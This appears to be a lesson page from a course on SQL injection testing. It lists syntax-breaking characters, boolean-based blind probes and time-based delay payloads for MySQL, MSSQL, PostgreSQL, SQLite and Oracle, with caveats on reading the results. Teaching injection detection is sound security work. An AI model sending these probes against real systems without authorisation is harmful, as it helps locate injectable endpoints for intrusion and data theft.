
# SQL Injection Fuzzing and Detection Techniques

Here is where the fun part begins!

You will start by **fuzzing**, which is a technique used to find bugs, errors, and security weaknesses by entering random, unexpected, or invalid data into a program.

A few examples would be entering random symbols, letters, special characters, or extremely large numbers into a field that expects a different type of data.

Remember to use **Pages 03 and 04** to understand where input is handled, how the SQL query is structured, and what results may indicate that fuzzing worked.

---

## 1. Raw Syntax Breakers

SQL contains characters that have special meanings. Unexpected responses to these characters may reveal problems with how the input is handled.

```
'
"
\
;
`
%
_
- 
#  
/  
*  
+  
=  
%00
```

---

## 2. Logic Probes (Boolean-Based Blind Testing)

When errors are hidden, Boolean-based testing relies on comparing the HTTP responses associated with true and false logical conditions.

### Numeric Logic

```
AND 1=1 
AND 1=0 
OR 1=1 
OR 1=0 
```

### String Logic

String logic follows the same concept but uses strings instead of numbers.

```
AND 'x'='x'
AND 'x'='y'
OR 'x'='x'
OR 'x'='y'
```

### Arithmetic Logic (Testing Whether the Database Processes Math)

```
1*56
```

```
4-2
```

### Numeric Input and Boundary Testing

```
1
```

```
0
```

```
-2
```

```
999999999999999999
```

**Note:** Numeric input and boundary testing could reveal unusual database behavior, but these values are not direct indicators of SQL injection.

---

## 3. Time Probes (Time-Based Blind Testing)

If the page never changes, time-based testing relies on differences in response time.

Delay functionality varies depending on the database type.

### MySQL / MariaDB

```
AND IF(1=1,SLEEP(5),0)
AND IF(1=2,SLEEP(5),0)
```

### MSSQL

```
;WAITFOR DELAY '0:0:5'
```

### PostgreSQL

```
;SELECT pg_sleep(5)
```

### SQLite

```
RANDOMBLOB(N)
```

**Note:** N represents the number of bytes generated, not the number of seconds to delay. SQLite does not have a built-in sleep function. RANDOMBLOB() generates random binary data and does not guarantee a specific delay.


### Oracle

```
DBMS_PIPE.RECEIVE_MESSAGE('a', 5)
```

**Note:** Requires proper database permissions, may return immediately if a message is available, and returns `1` on timeout, depending on the database configuration and SQL context.

---

**Note:** A slow response does not necessarily mean that SQL injection exists. Network issues, server load, and other factors can also cause delays.
